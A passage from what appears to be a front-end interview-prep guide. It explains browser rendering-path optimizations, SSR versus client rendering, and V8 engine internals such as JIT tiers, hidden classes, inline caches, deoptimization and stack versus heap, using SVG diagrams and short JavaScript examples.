  <text x="160" y="75" text-anchor="start" font-size="11.5" fill="var(--accent)">toggle: reflow</text>
  <text x="14" y="103" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">visibility: hidden</text>
  <rect x="14" y="110" width="40" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="34.0" y="128.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A</text>
  <rect x="58" y="110" width="40" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="102" y="110" width="40" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="122.0" y="128.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">C</text>
  <text x="160" y="120" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">space kept, not painted</text>
  <text x="160" y="137" text-anchor="start" font-size="11.5" fill="var(--accent)">toggle: repaint</text>
  <text x="14" y="165" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">opacity: 0</text>
  <rect x="14" y="172" width="40" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="34.0" y="190.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A</text>
  <rect x="58" y="172" width="40" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5" stroke-dasharray="4 3"/>
  <text x="78.0" y="190.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">B</text>
  <rect x="102" y="172" width="40" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="122.0" y="190.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">C</text>
  <text x="160" y="182" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">painted, fully transparent</text>
  <text x="160" y="199" text-anchor="start" font-size="11.5" fill="var(--accent)">toggle: composite*</text>
  <text x="200" y="231" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">A and C are neighbours of the hidden box B.</text>
  <text x="200" y="248" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">* Composite only if B is on its own layer.</text>
</svg>
```

Implications:
- **`display:none`** fully removes the box — toggling it forces **layout**. Cheapest memory/paint when hidden, most expensive to toggle.
- **`visibility:hidden`** keeps the box laid out (still occupies space) but skips painting — toggling is a **repaint**, no reflow.
- **`opacity:0`** still paints and can be **composited**; animating opacity is GPU-cheap, and the element still receives layout and (unless `pointer-events:none`) can be interactive.

This maps hiding techniques onto reflow/repaint/composite — a neat way to show you understand the pipeline, not just the CSS.

### Q13. What does it mean to "promote an element to its own layer," and what's the tradeoff?

The compositor can handle certain elements as **separate layers**, so changes to them (moving, fading via `transform`/`opacity`) are done by re-compositing on the **GPU** without re-running **layout or paint** on the main thread. You hint the browser to promote a layer with **`will-change: transform`** (or historically the `translateZ(0)` "hack"), and the browser also auto-promotes layers for certain content (video, canvas, animated transforms).

The win: **smooth, main-thread-independent animations** — a promoted element animating transform/opacity stays at 60fps even if JS is busy.

The tradeoff — **layer explosion**: each layer consumes GPU memory and adds compositing overhead. Promoting hundreds of elements (or slapping `will-change` on everything) can *hurt* performance and blow memory, especially on mobile. Rules: promote only the few elements you're actively animating, remove `will-change` when the animation ends, and measure layer count in DevTools' Layers panel. It's a scalpel, not a global setting — a good senior-nuance answer.

### Q14. Compare optimizing the loading path vs the runtime path — which CRP stages does each target?

Two distinct performance problems, both mapped onto the CRP:

- **Loading performance** targets the **front** of the path — getting to *first* paint fast. Levers: reduce **render-blocking CSS** (inline critical CSS), **`defer`/`async` JS**, **preconnect/preload**, shrink critical bytes, optimize TTFB, code-split so the initial bundle is small. Metrics: **FCP, LCP, TTFB**.
- **Runtime performance** targets the **repeated** back of the path — staying smooth *after* load as the user interacts. Levers: avoid **layout thrashing** (batch reads/writes), animate **transform/opacity** (composite, not reflow), break up **long tasks**, virtualize lists, debounce/throttle. Metrics: **INP, frame rate (60fps), long tasks**.

The unifying idea: loading optimization shortens the *first* trip through the pipeline; runtime optimization keeps *subsequent* trips (reflow → paint → composite per frame) under the 16.6ms budget. A strong candidate names which stage a given fix targets — e.g. "inlining critical CSS is a *loading* fix at the CSSOM stage; using `transform` for animation is a *runtime* fix at the composite stage." Both are unpacked in the two web-performance topics.

### Q15. What gets pixels on screen faster — list the highest-leverage CRP optimizations.

Ordered by typical impact:

1. **Cut render-blocking resources.** Inline **critical CSS** for above-the-fold; load the rest async. **`defer`/`async`** all non-critical scripts, and get synchronous scripts out of `<head>`.
2. **Reduce critical bytes.** Minify + compress (**brotli/gzip**) CSS/JS; remove unused CSS; **code-split** so the initial bundle only has what first paint needs.
3. **Start critical fetches early.** `rel="preconnect"`/`dns-prefetch` for third-party origins; `rel="preload"` for the LCP image, hero font, and critical CSS the preload scanner might miss.
4. **Optimize the LCP element.** Don't lazy-load the hero image; serve it in a modern format (AVIF/WebP) with correct dimensions; consider `fetchpriority="high"`.
5. **Improve TTFB.** CDN, edge caching, server-side caching — fix the server before blaming the front end.
6. **Avoid layout shift.** Reserve space for images/ads (width/height or `aspect-ratio`) so late-loading content doesn't shove the page (CLS).

The meta-point: **shorten the critical path (fewer/smaller blocking resources), start critical work sooner (hints), and don't block first paint with JS.** Then measure with Lighthouse + field data.

### Q16. How does server-side rendering change the critical rendering path compared to a client-rendered SPA?

A **client-rendered SPA (CSR)** ships a near-empty HTML shell plus a big JS bundle. The CRP to *meaningful* content is long: parse the shell (blank), download + parse + execute JS, *then* JS builds the DOM, *then* layout/paint. First contentful paint waits on JavaScript — a blank screen until the bundle runs.

**Server-side rendering (SSR)** sends fully-formed HTML for the initial view. The browser can run the normal CRP — DOM from real HTML, CSSOM, render tree, paint — and show content **before any app JS executes**. That's a much faster FCP/LCP. The cost is **hydration**: the JS still downloads and runs to attach event handlers and reconcile state onto the server HTML, and until hydration finishes the page can look ready but not be fully interactive (an INP/TTI gap).

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 268" role="img" aria-label="Client rendering shows content only after JavaScript runs, server rendering paints HTML first and hydrates later" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">CSR and SSR: when content appears</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Client-rendered</text>
  <rect x="14" y="50" width="62" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="45.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">shell</text>
  <rect x="80" y="50" width="96" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="128.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">download JS</text>
  <rect x="180" y="50" width="90" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="225.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">run JS</text>
  <rect x="274" y="50" width="112" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="330.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">content</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="21.0,92.0 263.0,92.0"/>
  <path d="M270.0,92.0L263.0,96.0L263.0,88.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M14.0,92.0L21.0,88.0L21.0,96.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="142" y="108" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">blank screen</text>
  <text x="14" y="140" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Server-rendered</text>
  <rect x="14" y="148" width="62" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="45.0" y="165.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">HTML</text>
  <rect x="80" y="148" width="80" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="120.0" y="165.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">content</text>
  <rect x="164" y="148" width="96" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="212.0" y="165.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">download JS</text>
  <rect x="264" y="148" width="72" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="300.0" y="165.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">hydrate</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="87.0,190.0 329.0,190.0"/>
  <path d="M336.0,190.0L329.0,194.0L329.0,186.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M80.0,190.0L87.0,186.0L87.0,194.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="208" y="206" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">visible, not fully interactive</text>
  <text x="200" y="243" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Order of events, not to scale. SSR takes JS off the path</text>
  <text x="200" y="260" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">to first paint and pays with hydration afterwards.</text>
</svg>
```

CRP framing: SSR **removes JavaScript from the critical path to first paint** (HTML paints directly) but adds hydration work afterward; CSR **puts JS squarely on the critical path** to first paint. This is the doorway to the rendering-strategies topic (CSR vs SSR vs SSG vs ISR, streaming, islands) and connects to the hydration-cost discussion.
## The JavaScript Engine

### Summary

**What this topic covers**

What actually happens between "the browser downloaded a `.js` file" and "your function ran fast." This topic is the guts of V8 (Chrome/Edge/Node) — with JavaScriptCore (Safari) and SpiderMonkey (Firefox) as close cousins — and the runtime data structures every front-end performance discussion silently assumes. Three concern areas: (1) the **compilation pipeline** — source → parse → AST → **bytecode** (the Ignition interpreter) → **JIT-optimized machine code** (the TurboFan/Sparkplug tier) and the **deoptimizations** that throw that work away; (2) the **object model that makes JS fast or slow** — **hidden classes / shapes** and **inline caches**, and why consistent object shapes and monomorphic call sites matter more than any micro-optimization; and (3) the **memory model** — the **call stack**, the **heap**, and **garbage collection** (generational, mark-and-sweep, the stop-the-world pauses that cause jank). The 16 questions here connect these internals to code you actually write: why a hot loop deopts, why `delete` is slow, why a leak grows the heap until GC can't help. This is the layer beneath [[the-event-loop-async-js]] and [[javascript-language-internals]].

**Mental model**

JS is not "interpreted" or "compiled" — it's **both, adaptively**. Think of V8 as a factory with two workers. The fast-to-start worker (Ignition) reads your bytecode and just runs it, line by line, immediately — no warmup, but not blazing. Meanwhile a profiler watches which functions run **hot** (called many times, loops that iterate a lot). Hot functions get handed to the optimizing worker (TurboFan), which makes **speculative assumptions** — "this parameter has always been a small integer, this object has always had shape X" — and compiles specialized machine code that's often 10-100x faster. The catch: if an assumption breaks (you suddenly pass a string, or mutate the object's shape), V8 must **deoptimize** — bail back to bytecode, discard the optimized code, and possibly re-optimize later. So the engine rewards **predictability**: same types, same object shapes, same code paths. The second mental shift: memory is automatic but not free. Objects live on the **heap**; the GC periodically walks reachable objects from roots (the stack, globals) and reclaims the rest. Anything still reachable is *kept*, even if you'll never use it again — that's every memory leak.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 237" role="img" aria-label="Source is parsed to an AST and bytecode; hot functions move from the Ignition interpreter to TurboFan machine code and fall back when a type assumption breaks" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">Fast code is a bet that can be lost</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="42" width="86" height="30" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="53" y="61.1" text-anchor="middle">Source</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="126" y="42" width="86" height="30" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="169" y="61.1" text-anchor="middle">AST</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="242" y="42" width="86" height="30" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="285" y="61.1" text-anchor="middle">Bytecode</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="96,57 116,57"/>
  <path fill="currentColor" fill-opacity=".8" d="M124,57L116,61.5L116,52.5Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="212,57 232,57"/>
  <path fill="currentColor" fill-opacity=".8" d="M240,57L232,61.5L232,52.5Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="285,72 285,90 75,90 75,100"/>
  <path fill="currentColor" fill-opacity=".8" d="M75,108L70.5,100L79.5,100Z"/>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="110" width="130" height="86" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="75" y="134.6" text-anchor="middle">Ignition</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="75" y="149.6" text-anchor="middle">interprets bytecode</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="75" y="164.6" text-anchor="middle">starts at once,</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="75" y="179.6" text-anchor="middle">records types seen</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="260" y="110" width="130" height="86" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="325" y="134.6" text-anchor="middle">TurboFan</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="325" y="149.6" text-anchor="middle">machine code</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="325" y="164.6" text-anchor="middle">built for the</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="325" y="179.6" text-anchor="middle">types seen so far</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="140,134 250,134"/>
  <path fill="currentColor" fill-opacity=".8" d="M258,134L250,138.5L250,129.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="199" y="125" text-anchor="middle">function runs hot</text>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="260,172 150,172"/>
  <path fill="var(--accent)" d="M142,172L150,167.5L150,176.5Z"/>
  <text fill="var(--accent)" font-size="12.5" font-weight="600" x="200" y="163" text-anchor="middle">deoptimize</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="190" text-anchor="middle">a new type or</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="205" text-anchor="middle">object shape</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="226" text-anchor="middle">Same types and same shapes keep code on the right.</text>
</svg>
```

**Key terms**

- **Ignition** — V8's bytecode interpreter; runs code immediately with no warmup, and collects type feedback.
- **TurboFan** — V8's optimizing JIT compiler; produces fast machine code from hot functions using speculative type assumptions. (Sparkplug is a fast non-optimizing baseline compiler between them.)
- **AST (Abstract Syntax Tree)** — the tree produced by parsing source; bytecode is generated from it.
- **JIT (Just-In-Time) compilation** — compiling to native code *at runtime*, guided by profiling, rather than ahead of time.
- **Deoptimization (deopt)** — bailing out of optimized machine code back to the interpreter when a speculative assumption is violated.
- **Hidden class / shape / map** — V8's internal descriptor of an object's structure (which properties, in which order, at which memory offsets). Objects with identical structure share one hidden class.
- **Inline cache (IC)** — a per-call-site cache remembering which hidden class(es) were seen, so property access skips the lookup. **Monomorphic** (1 shape) is fastest; **polymorphic** (2-4) is slower; **megamorphic** (many) falls back to a slow generic lookup.
- **Call stack** — the LIFO stack of function call frames; overflowing it (unbounded recursion) throws `RangeError: Maximum call stack size exceeded`.
- **Heap** — the region where objects, closures, and arrays are allocated; managed by the GC.
- **Generational GC** — splits the heap into a small **young/nursery** (fast, frequent minor GC via scavenging) and an **old** generation (infrequent major GC), exploiting that most objects die young.
- **Mark-and-sweep / mark-compact** — the major-GC algorithm: mark everything reachable from roots, sweep (reclaim) the rest, compact to reduce fragmentation.
- **Stop-the-world** — GC phases that pause JS execution; long pauses show up as dropped frames.

**Why interviewers ask this**

It separates people who *use* JS from people who *understand* it. A junior treats the engine as a black box: "JS is slow" or "JS is single-threaded and that's it." A senior can explain *why* a specific loop got slow — "the array went from packed-integers to holey-doubles, so element access deopted" — and fix it by keeping types stable. The strongest signal is the ability to reason about **speculation and deoptimization**: knowing that adding a property in a different order, or mixing types in an array, or using `arguments`, has a real cost. GC questions probe whether you understand that "the language has GC" is not the same as "you can't leak" — every senior has debugged a heap that grew until the tab crashed. You don't need to have written a JIT; you need to reason about the engine's incentives and connect them to Core Web Vitals (a stop-the-world pause is an INP problem).

**Common confusions**

- "JS is interpreted." — Modern JS is JIT-compiled adaptively; hot code runs as optimized native machine code, not interpreted bytecode.
- "The JIT always makes things faster." — Optimization can be *thrown away*. A polymorphic or deopting hot path can be slower than if it had stayed in the interpreter, plus you pay the compile cost.
- "Object property order doesn't matter." — For hidden classes it does: `{a, b}` and `{b, a}` are *different* shapes, so building objects in inconsistent order defeats inline caches.
- "`delete obj.x` just removes a property." — It mutates the hidden class into a slower "dictionary/deopted" mode; prefer setting to `null`/`undefined` on hot objects.
- "Garbage collection means no memory leaks." — GC reclaims *unreachable* memory. A forgotten timer, listener, or closure keeps objects reachable forever — that's a leak the GC will never fix.
- "The stack and heap are the same." — Primitives and frames live on the fixed-size stack; objects/closures live on the heap. Stack overflow and heap-out-of-memory are different failures.

**What follows from this topic**

The call stack here *is* the call stack in [[the-event-loop-async-js]] — the event loop only pulls the next task when the stack is empty, and a stop-the-world GC pause blocks it. Closures (a heap-allocation and a leak vector here) are dissected as a language feature in [[javascript-language-internals]]. Everything about hidden classes and deopts feeds runtime web performance: a janky scroll is often a hot handler that deopted or a GC pause. When you profile the DevTools Performance panel and see "Minor GC" sawteeth or long yellow "Scripting" bars, this is the topic that explains them.

### Q1. Is JavaScript interpreted or compiled?

Both, adaptively — this is the "trick question" warm-up. Modern engines like V8 use a **tiered JIT**:

1. Source is **parsed** into an **AST**.
2. The AST is compiled to **bytecode**, which the **Ignition** interpreter executes immediately (fast startup, collects type feedback).
3. Functions that run **hot** are handed to optimizing compilers (**Sparkplug** baseline, then **TurboFan**) that emit specialized **native machine code**.

So there's no ahead-of-time binary like C, but hot code absolutely runs as compiled machine code, not line-by-line interpretation. The right answer in an interview: "JavaScript is JIT-compiled — interpreted first for fast startup, then compiled to optimized native code for hot paths, with the ability to deoptimize back."

### Q2. Walk me through what V8 does from source text to running code.

```text
 source (.js)
    │  parse (lazy — outer functions parsed eagerly, inner deferred)
    ▼
   AST  ──► bytecode ──► Ignition (interpreter runs it, gathers type feedback)
                             │  function gets "hot"
                             ▼
                        Sparkplug (fast baseline machine code)
                             │  still hot + stable types
                             ▼
                        TurboFan (optimized machine code, speculative)
                             │  assumption violated
                             ▼
                        DEOPT ──► back to bytecode/Ignition
```

Key points to hit: **lazy parsing** (V8 skips fully parsing functions you never call, to cut startup cost — a reason huge bundles are slow to *parse*, not just download); **type feedback** collected by the interpreter drives what TurboFan can assume; and optimization is **speculative and reversible**. The whole design optimizes for "start fast, get faster where it matters."

### Q3. What are hidden classes (shapes) and why do they matter for performance?

JS objects are dynamic, but V8 makes property access fast by giving each object a **hidden class** (aka "shape" or "map") — an internal descriptor listing which properties exist, in what order, and at what memory offset. Objects created the same way share one hidden class, so V8 can access `obj.x` by a fixed offset instead of a hash lookup.

```javascript
function Point(x, y) {
  this.x = x;   // transitions to hidden class C1 (has x)
  this.y = y;   // transitions to C2 (has x, y)
}
const a = new Point(1, 2); // shape C2
const b = new Point(3, 4); // shape C2 — shared! fast

const c = new Point(5, 6);
c.z = 7;        // c now has a DIFFERENT shape (C3) — access sites see 2 shapes
delete a.x;     // deopts `a` into slow dictionary mode
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 262" role="img" aria-label="Adding x then y walks to shape C2 that a and b share, adding z later moves c to a different shape" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Hidden classes: each new property is a step</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Shapes</text>
  <rect x="14" y="64" width="70" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="49.0" y="83.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">empty</text>
  <rect x="124" y="64" width="60" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="154.0" y="83.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">x</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="84.0,79.0 117.0,79.0"/>
  <path d="M124.0,79.0L117.0,83.0L117.0,75.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="104.0" y="58" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">+ x</text>
  <text x="154.0" y="110" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">C1</text>
  <rect x="224" y="64" width="60" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="254.0" y="83.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">x, y</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="184.0,79.0 217.0,79.0"/>
  <path d="M224.0,79.0L217.0,83.0L217.0,75.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="204.0" y="58" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">+ y</text>
  <text x="254.0" y="110" text-anchor="middle" font-size="12.5" font-weight="600" fill="var(--accent)">C2</text>
  <rect x="324" y="64" width="64" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="356.0" y="83.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">x, y, z</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="284.0,79.0 317.0,79.0"/>
  <path d="M324.0,79.0L317.0,83.0L317.0,75.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="304.0" y="58" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">+ z</text>
  <text x="356.0" y="110" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">C3</text>
  <text x="14" y="150" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Objects</text>
  <rect x="176" y="150" width="70" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="211.0" y="168.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">a: 1, 2</text>
  <rect x="256" y="150" width="70" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="291.0" y="168.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">b: 3, 4</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="211.0,150.0 240.9,121.8"/>
  <path d="M246.0,117.0L243.7,124.7L238.2,118.9Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="291.0,150.0 266.6,122.3"/>
  <path d="M262.0,117.0L269.6,119.6L263.6,124.9Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="332" y="150" width="56" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="360.0" y="168.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">c</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="360.0,150.0 360.0,124.0"/>
  <path d="M360.0,117.0L364.0,124.0L356.0,124.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="14" y="196" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">a and b have the same shape: x sits at a fixed offset.</text>
  <text x="200" y="237" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">c.z = 7 gave c a shape of its own.</text>
  <text x="200" y="254" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Code that sees both a and c now handles two shapes.</text>
</svg>
```

Rules that follow: **initialize all properties in the constructor, in the same order**; don't add properties later or conditionally; avoid `delete`. Consistent shapes keep call sites **monomorphic**, which keeps inline caches hot.

### Q4. What is an inline cache, and what do monomorphic / polymorphic / megamorphic mean?

An **inline cache (IC)** is a small cache *at each property-access or call site* recording the hidden class(es) it has seen and the resolved offset/handler. Next time, if the object has the same shape, V8 skips the lookup entirely.

- **Monomorphic** — the site has only ever seen **1 shape**. Fastest; the IC is a direct hit.
- **Polymorphic** — **2 to ~4 shapes**. V8 keeps a small list and checks each; slower.
- **Megamorphic** — **many shapes**. V8 gives up caching and falls back to a generic (hash-table) lookup. Slowest.

```javascript
function getX(o) { return o.x; }   // this call site has one IC

getX({x: 1});           // monomorphic
getX({x: 1, y: 2});     // now polymorphic (different shape)
getX({a: 0, x: 1});     // more shapes → drifting toward megamorphic
```

The practical takeaway: write functions that receive **consistently-shaped objects**. This is why libraries and hot loops care so much about not passing "grab-bag" objects with varying keys through the same function.

### Q5. What is deoptimization, and what commonly triggers it?

TurboFan compiles a function under **assumptions** (this arg is a smi/small-integer, this object has shape X, this array is packed). If a later call violates an assumption, V8 **deoptimizes**: discards the optimized code, resumes in the interpreter, and may re-optimize later — but repeated deopt/reopt ("deopt loops") is a real perf sink.

Common triggers:
- **Type instability** — a function called with numbers then strings.
- **Changing object shape** after the fact (`obj.newProp = …`, `delete`).
- **Array kind transitions** — a packed integer array (`PACKED_SMI_ELEMENTS`) that gets a `double` or a hole (`arr[100] = x` leaving gaps → `HOLEY` kind) or a mixed type.
- **`try/catch`/`arguments`/`with`/`eval`** historically defeated optimization; most are fine now, but `arguments` leakage and `eval` still hurt.
- Reading `arguments` in odd ways, or using `arguments` alongside rest params.

You spot deopts in Chrome via `--trace-deopt` in Node, or by profiling and seeing a hot function that never stays "optimized."

### Q6. Explain the difference between the stack and the heap in JS.

The **call stack** is a fixed-size LIFO structure of **call frames** — each holds a function's local variables and return address. Primitive values (numbers, booleans, small strings inline) and references live here. It's fast (just move a pointer) and freed automatically when a function returns. Overflowing it — unbounded recursion — throws `RangeError: Maximum call stack size exceeded`.

The **heap** is a large, unstructured region where **objects, arrays, functions/closures** are allocated. Variables on the stack hold *references* (pointers) into the heap. The heap is managed by the **garbage collector**, and it's where memory leaks and out-of-memory crashes happen.

```javascript
function f() {
  const n = 42;            // n (primitive) → stack frame
  const o = { big: [] };   // o → reference on stack; {…} object → heap
}                          // frame popped; object eligible for GC if unreferenced
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 250" role="img" aria-label="The frame of f holds a number and a reference, the object and array it leads to are on the heap" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Stack frames point into the heap</text>
  <text x="90" y="42" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Call stack</text>
  <text x="290" y="42" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Heap</text>
  <rect x="14" y="52" width="152" height="142" rx="6" fill="currentColor" fill-opacity="0.12" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="90" y="72" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">frame of f()</text>
  <rect x="28" y="84" width="124" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="90.0" y="105.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">n = 42</text>
  <rect x="28" y="138" width="124" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="90.0" y="159.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">o = reference</text>
  <rect x="204" y="52" width="184" height="142" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
